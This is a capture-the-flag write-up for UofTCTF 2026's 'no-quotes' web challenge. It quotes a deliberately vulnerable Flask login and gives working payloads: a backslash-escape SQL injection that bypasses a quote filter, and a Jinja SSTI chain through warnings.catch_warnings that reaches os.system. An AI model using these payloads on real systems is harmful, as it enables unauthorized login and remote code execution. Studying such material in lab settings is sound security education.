# no-quotes

Hi! <3

This is a writeup for the first task from the `no-quotes` taskline of UofCTF Quals 2026. It wasn't hard, but it was still quite interesting to me.

The first task is quite simple. All important code can be found in [app.py](CTF/UofTCTF_quals_2026/sources/no-quotes/src/app.py):

```python
...
def waf(value: str) -> bool:
    blacklist = ["'", '"']
    return any(char in value for char in blacklist)

...

@app.post("/login")
def login():

    username = request.form.get("username", "")
    password = request.form.get("password", "")

    if waf(username) or waf(password):
        return render_template(
            "login.html",
            error="No quotes allowed!",
            username=username,
        )
    query = (
        "SELECT id, username FROM users "
        f"WHERE username = ('{username}') AND password = ('{password}')"
    )
    try:
        conn = get_db_connection()
        with conn.cursor() as cur:
            cur.execute(query)
            row = cur.fetchone()
    except pymysql.MySQLError:
        return render_template(
            "login.html",
            error=f"Invalid credentials.",
            username=username,
        )
    finally:
        try:
            conn.close()
        except Exception:
            pass

    if not row:
        return render_template(
            "login.html",
            error="Invalid credentials.",
            username=username,
        )

    session["user"] = row[1]
    return redirect(url_for("home"))


@app.get("/home")
def home():
    if not session.get("user"):
        return redirect(url_for("index"))
    return render_template_string(open("templates/home.html").read() % session["user"])

...
```

The first thing we can see is an SQL query constructed using an f-string -- a clear sign of an SQL injection vulnerability. As protection, quotes are stripped from the username and password by the `waf` function.

What other control characters do we have in SQL query language, besides quotes? Well, we have another sort of quotes -- backticks: ```, but they are useless inside the string. After thinking for some time, you might remember that strings stored in the database can also contain quotes -- and we need a way to include such strings in the insert query.

So, yes, instead of closing the quotes in this query, we can just escape some of them! Speaking more precisely, with:

```
username=aboba\
password=) UNION SELECT 1,2 -- 123
```

The query will be:

```sql
SELECT id, username FROM users WHERE username = ('aboba\') AND password = (') UNION SELECT 1, 2 -- 123')
```

Which is effectively `select 1, 2`, because there is no user with username `aboba\') AND password = (` in the database.

Using this, we can now log in as any user. Unfortunately, the flag is stored in the host filesystem, so we need to obtain a file read or RCE next.

Inspecting other routes in the app, we find an obvious SSTI in `/home` endpoint:

```python
@app.get("/home")
def home():
    if not session.get("user"):
        return redirect(url_for("index"))
    return render_template_string(open("templates/home.html").read() % session["user"])
```

With it, we can easily get RCE by setting our username to something like:

```
{{ [].__class__.__base__.__subclasses__()[240]()._module.sys.modules[<os>].system(<command>) }}
```

Here `[].__class__.__base__.__subclasses__()[240]` is class `warnings.catch_warnings` -- a not-so-widely-known way to get RCE, since it exposes the `sys` module via some of its properties. As far as I know, it works almost always because this is a built-in class present in most environments.

The only remaining challenge is to construct a string in Python without quotes -- but it's easy to do via something like:

```
[].__str__().encode().__class__([42, 43]).decode()
```

Here `[42, 43]` is an array of char codes of target string, and `[].__str__().encode().__class__` is a python `bytes` built-in class.

The final exploit can be found [here](CTF/UofTCTF_quals_2026/sources/no-quotes-2/exploit.py).

Now let's move to the 'revenge' task -- [no-quotes-2](CTF/UofTCTF_quals_2026/no_quotes2.md) -- which is much more interesting.
